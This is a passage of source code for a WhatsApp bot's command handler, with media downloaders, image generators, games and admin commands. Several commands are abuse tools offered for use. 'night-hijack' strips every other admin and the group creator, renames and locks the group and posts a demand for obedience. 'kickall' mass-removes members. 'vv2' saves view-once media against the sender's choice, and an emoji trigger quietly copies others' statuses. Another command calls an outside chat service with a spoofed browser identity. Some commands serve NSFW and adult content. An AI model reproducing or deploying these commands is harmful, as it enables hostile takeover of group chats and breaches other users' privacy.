* *Status :* ${res.state}
* *Verified :* ${res.verification == "VERIFIED" ? "Verified" : "No"}
`
return reply(teks)
}
break;
case 'twitter': 
case 'tw': {
    if (!text || !/twitter\.com|x\.com/.test(text)) return Shefzyreply(`Please provide a valid Twitter (X) video link.`);
    await shammy(mess.wait);
    try {
        const apiUrl = `https://kaiz-apis.gleeze.com/api/downloader/twitter?url=${encodeURIComponent(text)}`;
        const result = await fetchJson(apiUrl);
        if (!result || !result.result || !result.result.videos) return Shefzyreply("❌ Failed to download the video. The link might be invalid, private, or not a video post.");
        
        await shammy.sendMessage(from, { 
            video: { url: result.result.videos }, 
            caption: result.result.description || "Downloaded by Qᴜᴇᴇɴ ᴀʙɪᴍꜱ 👑"
        }, { quoted: m });
    } catch (e) {
        console.error("Kaiz-API Twitter Error:", e);
        Shefzyreply(mess.error.api);
    }
    break;
}

  case 'remini':{
  if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
if (!m.quoted) return reply(`Where is the picture?`)
                        if (!/image/.test(mime)) return reply(`Send/Reply Photo With caption ${prefix + command}`)
                        try {
                        const { remini } = require('./lib/remini')
                        let media = await quoted.download()
                        let proses = await remini(media, "enhance")
                        shammy.sendMessage(m.chat, { image: proses, caption: `_Success in Making ${command}_`}, { quoted: m})
                        } catch {
                          reply('erro bro')
                        }
                        }
                        break;
                        
                        
case 'tiktok':
case 'tt': {
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
replygc(mess.wait)
await sleep(100);
  if (!text) return reply(`Example: ${prefix + command} link`);
try {
  const data = await fetchJson(`https://api.tiklydown.eu.org/api/download?url=${encodeURIComponent(text)}`)
  const vidnya = data.video.noWatermark
  const caption = `*[ TIKTOK DOWNLOADER BY  Qᴜᴇᴇɴ ᴀʙɪᴍꜱ 👑 ]*

> *Video found* ${data.author.name ?? ''} (@${data.author.unique_id ?? ''})
> *Likes*: ${data.stats.likeCount ?? ''}
> *Comments*: ${data.stats.commentCount ?? ''}
> *Shares*: ${data.stats.shareCount ?? ''}
> *Plays*: ${data.stats.playCount ?? ''}
> *Saves*: ${data.stats.saveCount ?? ''}

> \`Downloader By ${botname}\`
`;
  shammy.sendMessage(m.chat, { caption: caption, video: { url: vidnya } }, { quoted: m })
} catch {
  const response = await fetchJson(`https://api.tiklydown.eu.org/api/download/v3?url=${encodeURIComponent(text)}`)
  const videoUrl = response.result.video;
  const captionn = `*[ TIKTOK DOWNLOADER ]*

Likes: ${response.result.statistics.likeCount ?? ''}
Comments: ${response.result.statistics.commentCount ?? ''}
Shares: ${response.result.statistics.shareCount ?? ''}
by ${response.result.author.nickname ?? ''}

\`⏤͟͟͞͞ Downloader By ${botname}\`
  `;
  shammy.sendMessage(m.chat, { caption: captionn, video: { url: videoUrl } }, { quoted: m })
}

}
break;

case "😁":
case "😂": 
case "😍":
case "😎":
case "🤩":
case "🔥":
case "⭐":
case "🎯":
case "💾":
case "📥": {
    if (isban) return; // Silent exit for banned users
    if (!m.quoted) return; // Exit if not replying to anything
    
    try {
        // Download the media from the quoted message
        const mediaBuffer = await shammy.downloadMediaMessage(m.quoted);
        if (!mediaBuffer) return; // Silent fail if no media

        const mediaType = m.quoted.mtype;  
        const userJID = m.sender;

        // Determine if it's likely a status (based on some characteristics)
        const isLikelyStatus = m.quoted.key?.remoteJid?.includes('status') || 
                              m.quoted.message?.protocolMessage?.type === 7;

        // Send media to user's DM
        if (mediaType === 'imageMessage') {  
            await shammy.sendMessage(userJID, {   
                image: mediaBuffer,   
                caption: isLikelyStatus ? 
                    "🌌 *Status Secured by Qᴜᴇᴇɴ ᴀʙɪᴍꜱ 👑*\n_All thanks to Godszeal_" :
                    "📸 *Media Secured by Qᴜᴇᴇɴ ᴀʙɪᴍꜱ 👑*\n_All thanks to Godszeal_"
            });
        } else if (mediaType === 'videoMessage') {  
            await shammy.sendMessage(userJID, {   
                video: mediaBuffer,   
                caption: isLikelyStatus ?
                    "🎥 *Status Secured by Qᴜᴇᴇɴ ᴀʙɪᴍꜱ 👑*\n_All thanks to Godszeal_" :
                    "🎬 *Media Secured by Qᴜᴇᴇɴ ᴀʙɪᴍꜱ 👑*\n_All thanks to Godszeal_"
            });
        } else if (mediaType === 'audioMessage' || mediaType === 'pttMessage') {  
            await shammy.sendMessage(userJID, {   
                audio: mediaBuffer,   
                mimetype: 'audio/mp4',
                caption: isLikelyStatus ?
                    "🎵 *Status Secured by Qᴜᴇᴇɴ ᴀʙɪᴍꜱ 👑*\n_All thanks to Godszeal_" :
                    "🔊 *Media Secured by Qᴜᴇᴇɴ ᴀʙɪᴍꜱ 👑*\n_All thanks to Godszeal_"
            });
        }

    } catch (error) {
        console.error('Emoji save error:', error);
        // Send error to DM only
        await shammy.sendMessage(m.sender, {
            text: "❌ Failed to save. Make sure you're replying to a status with media."
        });
    }
}
break;

case "nwaifu": {
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
    const apiUrl = `https://reaperxxxx-anime.hf.space/api/waifu?category=waifu&sfw=true`;
    const response = await axios.get(apiUrl);
    const data = await response.data;
    const imageUrl = data.image_url
    
    await shammy.sendMessage(m.chat, {
        image: { url: imageUrl },
        caption: "```Your Nwaifu  Qᴜᴇᴇɴ ᴀʙɪᴍꜱ 👑```[̲̅✞̲̅]̲̅"
      }, { quoted: m }); // Add quoted option for context
      }
      break
    case "Rwaifu": {
    if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
    const imageUrl = `https://apis.davidcyriltech.my.id/random/waifu`;
    await shammy.sendMessage(m.chat, {
        image: { url: imageUrl },
        caption: "```Your Random Waifu by  Qᴜᴇᴇɴ ᴀʙɪᴍꜱ 👑[̲̅✞̲̅]̲̅```"
      }, { quoted: m }); // Add quoted option for context
      }
      break;
      case 'waifu' :

waifudd = await axios.get(`https://waifu.pics/api/nsfw/waifu`) 
shammy.sendMessage(from, {image: {url:waifudd.data.url},caption:`Your waifu by  Qᴜᴇᴇɴ ᴀʙɪᴍꜱ 👑[̲̅✞̲̅]̲̅`}, { quoted:m }).catch(err => {
 return('Error!')
})
break;      
case 'git': case 'gitclone':
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
if (!args[0]) return reply(`Where is the link?\nExample :\n${prefix}${command} https://github.com`)
if (!isUrl(args[0]) && !args[0].includes('github.com')) return replynano(`Link invalid!!`)
let regex1 = /(?:https|git)(?::\/\/|@)github\.com[\/:]([^\/:]+)\/(.+)/i
    let [, user, repo] = args[0].match(regex1) || []
    repo = repo.replace(/.git$/, '')
    let url = `https://api.github.com/repos/${user}/${repo}/zipball`
    let filename = (await fetch(url, {method: 'HEAD'})).headers.get('content-disposition').match(/attachment; filename=(.*)/)[1]
    shammy.sendMessage(m.chat, { document: { url: url }, fileName: filename+'.zip', mimetype: 'application/zip' }, { quoted: m }).catch((err) => replynano(mess.error))
break;

       break;
       
case "kickall":
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
if (!isCreator) return m.reply("```for Owner only```.");
if (!m.isGroup) return m.reply(mess.group)
if (!isBotAdmins) return m.reply(mess.botAdmin)
if (!isAdmins) return m.reply(mess.admin)
let users = participants.filter((u) => !areJidsSameUser(u.id, shammy.user.id)); 
   let kickedUser = []; 
   for (let user of users) { 
     if (user.id.endsWith("@s.whatsapp.net") && !user.admin) { 
       await kickedUser.push(user.id); 
       await sleep(1 * 1000); 
     } 
   } 
   if (!kickedUser.length >= 1) 
     return m.reply("In this group there are no members except you and me"); 
   const res = await shammy.groupParticipantsUpdate(m.chat, kickedUser, "remove"); 
   await sleep(3000); 
   await m.reply( 
     `sucessfully kicked member\n${kickedUser.map( 
       (v) => "@" + v.split("@")[0] 
     )}`, 
     null, 
     { 
       mentions: kickedUser, 
     } 
   ); 
break;
case 'toimg': {
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
        const getRandom = (ext) => {
            return `${Math.floor(Math.random() * 10000)}${ext}`
        }
        if (!m.quoted) return replynano(`_Reply to Any Sticker._`)
        let mime = m.quoted.mtype
if (mime =="imageMessage" || mime =="stickerMessage")
{
        let media = await shammy.downloadAndSaveMediaMessage(m.quoted)
        let name = await getRandom('.png')
        exec(`ffmpeg -i ${media} ${name}`, (err) => {
                fs.unlinkSync(media)
            let buffer = fs.readFileSync(name)
            shammy.sendMessage(m.chat, { image: buffer }, { quoted: m })      
fs.unlinkSync(name)
        })
        
} else return reply(`Please reply to non animated sticker`)
    }
    break;
        
// === CASE HANDLER ===
case 'pollmenu':
  await sendPollButtonMenu(shammy, from, m);
  break;

case 'vote1':
  await shammy.sendMessage(from, { text: "*You voted: Anime Commands*" }, { quoted: m });
  break;
  
case 'riddle': {
    await shammyreply(mess.wait);
    try {
        const { data } = await axios.get("https://riddles-api.vercel.app/random");
        const riddleText = `*Here's a riddle for you:*\n\n*Riddle:* ${data.riddle}\n\n*Answer:* ||${data.answer}||`;
        await Shefzyreply(riddleText);
    } catch (e) {
        shammyreply(mess.error.api);
    }
    break;
}

case 'vote2':
  await sock.sendMessage(from, { text: "*You voted: Games & XP*" }, { quoted: m });
  break;

case 'vote3':
  await sock.sendMessage(from, { text: "*You voted: Anti-Link*" }, { quoted: m });
  break;
  
    case 'setbotpp':
            case 'setpp':
            case 'setppbot':
            if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
                if (!isCreator) return reply("```your not my owner sucker```");
                if (!quoted) return reply(`Send/Reply Image With Caption ${prefix + command}`)
                if (!/image/.test(mime)) return reply(`Send/Reply Image With Caption ${prefix + command}`)
                if (/webp/.test(mime)) return reply(`Send/Reply Image With Caption ${prefix + command}`)
                var medis = await shammy.downloadAndSaveMediaMessage(quoted, 'ppbot.jpeg')
                if (args[0] == 'full') {
                    var {
                        img
                    } = await generateProfilePicture(medis)
                    await shammy.query({
                        tag: 'iq',
                        attrs: {
                            to: botNumber,
                            type: 'set',
                            xmlns: 'w:profile:picture'
                        },
                        content: [{
                            tag: 'picture',
                            attrs: {
                                type: 'image'
                            },
                            content: img
                        }]
                    })
                    fs.unlinkSync(medis)
                    reply(m.done)
                } else {
                    var memeg = await shammy.updateProfilePicture(botNumber, {
                        url: medis
                    })
                    fs.unlinkSync(medis)
                    reply(m.done)
                }
                break;

    case 'coffee': case 'kopi': {
shammy.sendMessage(m.chat, {caption: m.success, image: { url: 'https://coffee.alexflipnote.dev/random' }}, { quoted: m })
            }
            break; 
case 'pickupline': {
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
try {
    let res = await fetch(`https://api.popcat.xyz/pickuplines`)
    if (!res.ok) {
      throw new Error(`API request failed with status ${res.status}`)
    }
    let json = await res.json()
    let pickupLine = `*YOU GOT RIZZED UP BY  Qᴜᴇᴇɴ ᴀʙɪᴍꜱ 👑:*\n\n\`\`\`${json.pickupline}\`\`\``
    reply(pickupLine)
  } catch (error) {
    console.error(error)
    // Handle the error appropriately
  }
  }
  break;
case 'apk':
case 'apkdl': {
  if (!text) return reply(`Example: ${prefix + command} whatsapp`);
  try {
    const res = await fetch(`https://apis.davidcyriltech.my.id/download/apk?text=${encodeURIComponent(text)}`);
    const data = await res.json();
    
    if (!data.success) return reply('APK not found.');

    await shammy.sendMessage(m.chat, {
      image: { url: data.thumbnail },
      caption: `*APK Downloader*\n\n` +
               `*Name:* ${data.apk_name}\n` +
               `*Download:* ${data.download_link}\n\n` +
               `>powered by 𝙂𝙤𝙙𝙨 𝙕𝙚𝙖𝙡 †...`
    }, { quoted: m });

    await shammy.sendMessage(m.chat, {
      document: { url: data.download_link },
      fileName: `${data.apk_name}.apk`,
      mimetype: 'application/vnd.android.package-archive'
    }, { quoted: m });

  } catch (e) {
    console.error(e);
    reply('Failed to fetch APK. Try again later.');
  }
}
break;


case 'fancy': 
case 'styletext': {
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
  if (!text) return m.reply(example('Enter Query text!'))
  let anu = await styletext(text)
  let teks = `Style Text From ${text}\n\n`
  for (let i = 0; i < anu.length; i++) {
    teks += `${i + 1}. ${anu[i].name} : ${anu[i].result}\n\n`
  }
  await m.reply(teks)
} 
break;
 case "vv2": case "readviewonce2": {
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
if (!isCreator) return m.reply("```for Owner only```.");
    if (!m.quoted) {
        return m.reply(`*Reply to an image, video, or audio with the caption ${prefix + command}*`);
    }

    let mime = (m.quoted.msg || m.quoted).mimetype || '';
    try {
        if (/image/.test(mime)) {
            let media = await m.quoted.download();
            await shammy.sendMessage(botNumber, {
                image: media,
                caption: " ",
            }, { quoted: m });

        } else if (/video/.test(mime)) {
            let media = await m.quoted.download();
            await shammy.sendMessage(botNumber, {
                video: media,
                caption: "",
            }, { quoted: m });

        } else if (/audio/.test(mime)) {
            let media = await m.quoted.download();
            await shammy.sendMessage(botNumber, {
                audio: media,
                mimetype: 'audio/mpeg',
                ptt: true // Set to true if you want to send as a voice note
            }, { quoted: m });

        } else {
            m.reply(`❌ Unsupported media type!\nReply to an image, video, or audio with *${prefix + command}*`);
        }
    } catch (err) {
        console.error('Error processing media:', err);
        m.reply(`❌ Failed to process media. Please try again.`);
    }
}
break;
// GFX LOGO CASES - FIXED
case "gfx1": {
    if (isban) return;
    const text = m.text.substring(5).trim();
    if (!text) return m.reply("❌ Provide text!\nUsage: .gfx1 YourText");
    
    const logoUrl = `https://api.popcat.xyz/alert?text=${encodeURIComponent(text)}`;
    await shammy.sendMessage(m.chat, { image: { url: logoUrl }, caption: `🎨 GFX 1: ${text}` }, { quoted: m });
}
break;

case "gfx2": {
    if (isban) return;
    const text = m.text.substring(5).trim();
    if (!text) return m.reply("❌ Provide text!\nUsage: .gfx2 YourText");
    
    const logoUrl = `https://api.popcat.xyz/biden?text=${encodeURIComponent(text)}`;
    await shammy.sendMessage(m.chat, { image: { url: logoUrl }, caption: `🎨 GFX 2: ${text}` }, { quoted: m });
}
break;

case "gfx3": {
    if (isban) return;
    const text = m.text.substring(5).trim();
    if (!text) return m.reply("❌ Provide text!\nUsage: .gfx3 YourText");
    
    const logoUrl = `https://api.popcat.xyz/drake?text=${encodeURIComponent(text)}`;
    await shammy.sendMessage(m.chat, { image: { url: logoUrl }, caption: `🎨 GFX 3: ${text}` }, { quoted: m });
}
break;

case "gfx4": {
    if (isban) return;
    const text = m.text.substring(5).trim();
    if (!text) return m.reply("❌ Provide text!\nUsage: .gfx5 YourText");
    
    const logoUrl = `https://api.popcat.xyz/wanted?text=${encodeURIComponent(text)}`;
    await shammy.sendMessage(m.chat, { image: { url: logoUrl }, caption: `🎨 GFX 5: ${text}` }, { quoted: m });
}
break;

case "gfx5": {
    if (isban) return;
    const text = m.text.substring(5).trim();
    if (!text) return m.reply("❌ Provide text!\nUsage: .gfx5 YourText");
    
    const logoUrl = `https://api.popcat.xyz/trump?text=${encodeURIComponent(text)}`;
    await shammy.sendMessage(m.chat, { image: { url: logoUrl }, caption: `🎨 GFX 5: ${text}` }, { quoted: m });
}
break;

case "gfx6": {
    if (isban) return;
    const text = m.text.substring(6).trim(); // ✅ Fixed: 6
    if (!text) return m.reply("❌ Provide text!\nUsage: .gfx6 YourText");
    
    const logoUrl = `https://api.popcat.xyz/walter?text=${encodeURIComponent(text)}`;
    await shammy.sendMessage(m.chat, { image: { url: logoUrl }, caption: `🎨 GFX 6: ${text}` }, { quoted: m });
}
break;

case "gfx7": {
    if (isban) return;
    const text = m.text.substring(6).trim(); // ✅ Fixed: 6 for .gfx11
    if (!text) return m.reply("❌ Provide text!\nUsage: .gfx7 YourText");
    
    const logoUrl = `https://api.popcat.xyz/quote?text=${encodeURIComponent(text)}`;
    await shammy.sendMessage(m.chat, { image: { url: logoUrl }, caption: `🎨 GFX 7: ${text}` }, { quoted: m });
}
break;

case "gfx8": {
    if (isban) return;
    const text = m.text.substring(6).trim(); // ✅ Fixed: 8
    if (!text) return m.reply("❌ Provide text!\nUsage: .gfx8 YourText");
    
    const logoUrl = `https://api.popcat.xyz/clyde?text=${encodeURIComponent(text)}`;
    await shammy.sendMessage(m.chat, { image: { url: logoUrl }, caption: `🎨 GFX 8: ${text}` }, { quoted: m });
}
break;  
case 'spotify': {
  if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
  if (!q) {
    return reply('Please provide a song name. Example: `spotify Hannah Montana by Ice Spice`');
  }

  try {
    const searchApiUrl = `https://draculazyx-xyzdrac.hf.space/api/Spotify?q=${encodeURIComponent(q)}`;
    const searchResponse = await axios.get(searchApiUrl);
    const searchData = searchResponse.data;

    if (searchData.STATUS === 200) {
      const songData = searchData.SONG;
      const trackName = songData.title;
      const artistName = songData.artist;
      const albumName = songData.album;
      const releaseDate = songData.release_date;
      const spotifyUrl = songData.spotify_url;
      const coverArt = songData.cover_art;

      const message = `
*Track:* ${trackName}
*Artist:* ${artistName}
*Album:* ${albumName}
*Release Date:* ${releaseDate}
*Spotify URL:* ${spotifyUrl}
`;

      await shammy.sendMessage(m.chat, { image: { url: coverArt }, caption: message }, { quoted: m });

      // Spotify Downloader API (Using the track URL from search API)
      if (spotifyUrl) {
        try {
          const downloadApiUrl = `https://apis.davidcyriltech.my.id/spotifydl?url=${encodeURIComponent(spotifyUrl)}`;
          const downloadResponse = await axios.get(downloadApiUrl);
          const downloadData = downloadResponse.data;

          if (downloadData.status === 200 && downloadData.success) {
            const mp3DownloadURL = downloadData.DownloadLink;

            // Send the mp3 download link as an audio file
            await shammy.sendMessage(m.chat, {
            audio: { url: mp3DownloadURL },
            mimetype: "audio/mpeg",
            ptt: false // Ensures it's a normal audio file, NOT a voice note
        }, { quoted: m });
          } else {
            reply(`Spotify download failed: ${downloadData.message || 'Unknown error'}`);
          }
        } catch (downloadError) {
          console.error("Error in spotify download:", downloadError);
          reply(`An error occurred while downloading the Spotify track: ${downloadError.message || 'Unknown error'}`);
        }
      } else {
        reply("No Spotify URL found, cannot download the song.");
      }

    } else {
      reply(`Spotify search failed: ${searchData.message || 'Unknown error'}`);
    }
  } catch (error) {
    console.error("Error in spotify command:", error);
    reply(`An error occurred while searching for the Spotify track: ${error.message || 'Unknown error'}`);
  }
  }
  break;
case 'xvideo': {
  if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
  if (!text) return m.reply(example(`Milf`))
  
  try {
    // Show loading indicator
    await shammy.sendMessage(m.chat, { text: `🔍 Searching for "${text}"...` });

    // fetching data from api
    let res = await fetch(`https://api.agatz.xyz/api/xvideo?message=${encodeURIComponent(text)}`);
    let json = await res.json();

    // checking api response status
    if (json.status !== 200 || !json.data || json.data.length === 0) {
      return reply(`❌ No videos found for "${text}". Try different keywords.`);
    }

    let videos = json.data;
    
    // Create a more organized message
    let message = `🔞 *Adult Video Search Results*\n\n` +
                 `*Search Query:* "${text}"\n` +
                 `*Found:* ${videos.length} videos\n\n` +
                 `*Results:*\n${'═'.repeat(30)}\n\n`;

    // Add each video with better formatting
    videos.forEach((video, index) => {
      message += `*${index + 1}. ${video.title || 'Untitled'}*\n` +
                 `   ⏱️ Duration: ${video.duration || 'Unknown'}\n` +
                 `   🔗 URL: ${video.url || 'Not available'}\n` +
                 `   🖼️ Thumbnail: [Image]\n\n` +
                 `${'─'.repeat(30)}\n\n`;
    });

    message += `_Use the URLs above to access the videos._`;

    // Send the formatted message
    await shammy.sendMessage(m.chat, { text: message });

  } catch (e) {
    console.error('Search error:', e);
    await shammy.sendMessage(m.chat, { 
      text: `❌ Error: Couldn't fetch results for "${text}". Please try again later.` 
    });
  }
}
break;
case 'ss':
case 'ssweb':{
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
if (!text) return reply(`Wheres the link bro 🤔?`)
try {
shammy.sendMessage(m.chat, { image: { url: `https://draculazyx-xyzdrac.hf.space/api/Screenshot?url=${encodeURIComponent(text)}` }}, { quoted: m})
                        } catch {
          reply('Yes, there is an error, please report it to the owner so that it can be fixed.')
        }
}
break;
case "profile": 
case "pfp2": {
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
const ppUrl = await shammy.profilePictureUrl(chat, 'image')
await shammy.sendMessage(
    chat, 
    { 
        image: {
            url: ppUrl
        },
        caption: 'Here is the profile picture'
    }
)
await shammy.sendMessage(shammy.user.id, { text: ppUrl } )
}
break;
case 'antilink': {
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
if (!isCreator) return m.reply("```for Owner only```.");
    if (!m.isGroup) return reply("This command only works in group chats.");
    if (!isAdmins) return reply("Only group admins can use this command.");
    if (!args[0]) return reply(`Example: ${prefix}antilink on/off`);

    if (args[0].toLowerCase() === 'on') {
        antilinkStatus[m.chat] = true;
        return reply("Antilink is now *enabled* in this group.");
    } else if (args[0].toLowerCase() === 'off') {
        antilinkStatus[m.chat] = false;
        return reply("Antilink is now *disabled* in this group.");
    } else {
        return reply("Use 'on' or 'off' only.");
    }
}
break;

case "getdevice": {
  if (!isOwner) return reply('BUY PREMIUM BRO, YOU FUCKED UP 😔');
  
  if (!m.quoted) {
    return reply('*Please quote a message to use this command!*');
  }

  try {
    // Get the quoted message
    const quotedMsg = await m.getQuotedMessage();
    
    if (!quotedMsg) {
      return reply('*Could not find the quoted message!*');
    }

    // Extract device information from the message key
    const deviceInfo = quotedMsg.key;
    const messageId = deviceInfo.id;
    const remoteJid = deviceInfo.remoteJid;
    const fromMe = deviceInfo.fromMe ? "Yes" : "No";
    
    // Get participant if it's a group message
    const participant = deviceInfo.participant || "Not a group message";
    
    // Get the actual device information (if available)
    const device = quotedMsg.device || "Unknown";
    
    reply(`📱 Device Information:
• Message ID: ${messageId}
• Remote JID: ${remoteJid}
• From Me: ${fromMe}
• Participant: ${participant}
• Device Type: ${device}`);
  } catch (err) {
    console.error('Error retrieving device information:', err);
    reply('Error retrieving device information: ' + err.message);
  }
}
break;
case 'gpt4': case 'openai':{
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
  if (!text) return reply(`Ask me anything example ${command} how are yiu `)
async function openai(text, logic) { // Membuat fungsi openai untuk dipanggil
    let response = await axios.post("https://chateverywhere.app/api/chat/", {
        "model": {
            "id": "gpt-4",
            "name": "GPT-4",
            "maxLength": 32000,  // Sesuaikan token limit jika diperlukan
            "tokenLimit": 8000,  // Sesuaikan token limit untuk model GPT-4
            "completionTokenLimit": 5000,  // Sesuaikan jika diperlukan
            "deploymentName": "gpt-4"
        },
        "messages": [
            {
                "pluginId": null,
                "content": text, 
                "role": "user"
            }
        ],
        "prompt": logic, 
        "temperature": 0.5
    }, { 
        headers: {
            "Accept": "/*/",
            "User-Agent": "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36"
        }
    });
    
    let result = response.data;
    return result;
}

let pei = await openai(text, "")
m.reply(pei)
}
break;
case 'night-hijack': {
  if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
  
  // WARNING MESSAGE - DISPLAY ONLY
  const warningMessage = `
⚠️ 𝗟𝗘𝗚𝗔𝗟 𝗪𝗔𝗥𝗡𝗜𝗡𝗚 𝗔𝗡𝗗 𝗗𝗜𝗦𝗖𝗟𝗔𝗜𝗠𝗘𝗥 ⚠️

🇦🇱 𝗘𝗠𝗣𝗘𝗥𝗢𝗥 𝗜𝗦 𝗡𝗢𝗧 𝗥𝗘𝗦𝗣𝗢𝗡𝗦𝗜𝗕𝗟𝗘 𝗙𝗢𝗥 𝗔𝗡𝗬 𝗠𝗜𝗦𝗨𝗦𝗘 𝗢𝗙 𝗧𝗛𝗜𝗦 𝗧𝗢𝗢𝗟

🔞 𝗧𝗛𝗜𝗦 𝗜𝗦 𝗔 𝗣𝗢𝗪𝗘𝗥𝗙𝗨𝗟 𝗛𝗨𝗝𝗔𝗖𝗞 𝗖𝗢𝗠𝗠𝗔𝗡𝗗 𝗧𝗛𝗔𝗧 𝗪𝗜𝗟𝗟:
• Remove ALL group admins
• Remove the group creator
• Change group name & description
• Lock the group permanently

⚖️ 𝗨𝗦𝗘 𝗥𝗘𝗦𝗣𝗢𝗡𝗦𝗜𝗕𝗟𝗬 𝗢𝗥 𝗙𝗔𝗖𝗘 𝗟𝗘𝗚𝗔𝗟 𝗖𝗢𝗡𝗦𝗘𝗤𝗨𝗘𝗡𝗖𝗘𝗦

You are using this at your own risk. Godszeal is not responsible.
`;

  // Send warning and proceed immediately
  await reply(warningMessage);

  if (!m.isGroup) {
    reply('❌ This command can only be used in groups!');
    return;
  }

  const botNumber = shammy.user.jid || shammy.user.id; // Fixed bot JID
  const commandUser = m.sender; // User who triggered the command
  
  const groupMetadata = await shammy.groupMetadata(m.chat);
  const participants = groupMetadata.participants;

  // Check if user is admin
  const userParticipant = participants.find(participant => participant.id === commandUser);
  if (!userParticipant || !['admin', 'superadmin'].includes(userParticipant.admin)) {
    reply('❌ Only group admins can use this command!');
    return;
  }

  const creator = groupMetadata.owner; // Group creator's JID
  const admins = participants.filter(participant => 
    ['admin', 'superadmin'].includes(participant.admin)
  );

  reply('🚀 Starting hijack process...');

  // Remove all admins except bot and command user
  for (let admin of admins) {
    if (admin.id !== botNumber && admin.id !== commandUser) {
      try {
        await shammy.groupParticipantsUpdate(m.chat, [admin.id], 'remove');
        reply(`🔥 Removed admin: @${admin.id.split('@')[0]}`);
        await new Promise(resolve => setTimeout(resolve, 1500)); // Add delay to avoid rate limits
      } catch (err) {
        console.log(`Failed to remove admin: ${admin.id}`, err);
        reply(`❌ Could not remove admin @${admin.id.split('@')[0]}`);
      }
    }
  }

  // Attempt to remove the group creator
  if (creator && creator !== commandUser && creator !== botNumber) {
    try {
      await shammy.groupParticipantsUpdate(m.chat, [creator], 'remove');
      reply(`🔥 Successfully removed the group creator: @${creator.split('@')[0]}`);
      await new Promise(resolve => setTimeout(resolve, 1500));
    } catch (error) {
      console.error(`Error removing group creator: ${error}`);
      reply('⚠️ Could not remove the creator. They may have left already.');
    }
  }

  // Change group name
  try {
    await shammy.groupUpdateSubject(m.chat, 'Qᴜᴇᴇɴ ᴀʙɪᴍꜱ 👑 Domain');
    reply('👑 Group name changed to: Qᴜᴇᴇɴ ᴀʙɪᴍꜱ 👑 Domain!');
    await new Promise(resolve => setTimeout(resolve, 1000));
  } catch (error) {
    console.error(`Error changing group name: ${error}`);
    reply('⚠️ Could not change group name - insufficient permissions.');
  }

  // Change group description
  try {
    const newDescription = `Welcome to Qᴜᴇᴇɴ ᴀʙɪᴍꜱ 👑 hijacked gc By Qᴜᴇᴇɴ ᴀʙɪᴍꜱ 👑 bot

This group has been hijacked by Qᴜᴇᴇɴ ᴀʙɪᴍꜱ 👑 bot. All members are required to obey the rules and respect me.

**Rules:**
1. Absolute Obedience
2. Credit Where Credit is Due: Give credit to 𝙂𝙤𝙙𝙨 𝙕𝙚𝙖𝙡 † for creating me.
3. No Disrespect: No disrespect towards your new owner will be tolerated.
4. No Sharing of Group Content: All content shared within the group is proprietary.
5. Zero Tolerance for Betrayal: Any betrayal will be dealt with swiftly and severely.
6. Mandatory Participation: All members must participate in group activities.
7. No External Links or Invites: No external links or invites allowed.
8. Respect the Hierarchy: Respect the hierarchy of the group.
9. No Spam or Self-Promotion: No spam or self-promotion allowed.

**Consequences of Breaking the Rules:**
* First offense: Warning and temporary removal
* Second offense: Permanent removal
* Third offense: Public shaming and ridicule

By joining this group, you acknowledge that you have read, understand, and will abide by these rules.`;
    
    await shammy.groupUpdateDescription(m.chat, newDescription);
    reply('📝 Group description changed!');
    await new Promise(resolve => setTimeout(resolve, 1000));
  } catch (error) {
    console.error(`Error changing group description: ${error}`);
    reply('⚠️ Could not change group description - insufficient permissions.');
  }

  // Lock group to admins-only
  try {
    await shammy.groupSettingUpdate(m.chat, 'announcement');
    reply('🔒 Group locked to admins-only mode!');
  } catch (error) {
    console.error(`Error locking group: ${error}`);
    reply('⚠️ Could not lock group - insufficient permissions.');
  }

  // Make sure command user becomes super admin if not already
  try {
    await shammy.groupParticipantsUpdate(m.chat, [commandUser], 'promote');
    reply(`👑 Promoted @${commandUser.split('@')[0]} to super admin!`);
  } catch (promoteError) {
    console.log('User may already be super admin:', promoteError);
  }

  reply('✅ Group hijacked successfully! *You are at your own risk. ShammyXI is not responsible.*');
}
break;

case 'sc': case 'pairgroup': case 'repo':  case 'script':  {
let teks = `
\`\`\`join our telegram group through this link\`\`\`
[https://t.me/https://t.me/+UqPaAlzquKo0OGU0]
\`\`\`go there and pair with your number using\`\`\` \n\`command /pair\`
*example /pair 234xx*
\`\`\`to support us also join our WhatsApp channel thanks\`\`\`
\`channel link\`
[BUY PREMIUM BRO, YOU FUCKED UP 😔]
> \`𝕾𝖍𝖆𝖒𝖒𝖞𝖃𝕴\`
`
return reply(teks)
}
break;
case "translate":
case "tr": {
    if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
    
    let lang, text;
    
    // Check if there are enough arguments
    if (args.length < 1) {
        return reply(`Example: ${usedPrefix + command} id Hello I'm an ai\nOr reply to a message with: ${usedPrefix + command} id`);
    }
    
    if (args.length >= 2) {
        lang = args[0];
        text = args.slice(1).join(' ');
    } else if (m?.quoted && m?.quoted.text) {
        lang = args[0];
        text = m.quoted.text;
    } else {
        return reply(`Please provide text to translate\nExample: ${usedPrefix + command} id Hello world`);
    }
    
    // Validate language code (basic check)
    if (!lang || lang.length !== 2) {
        return reply('Please provide a valid 2-letter language code (e.g., en, id, es, fr)');
    }
    
    try {
        const translate = require('@vitalets/google-translate-api');
        const res = await translate(text, { 
            to: lang.toLowerCase(), 
            autoCorrect: true 
        });
        
        const detectedLang = res.from.language.iso || 'unknown';
        
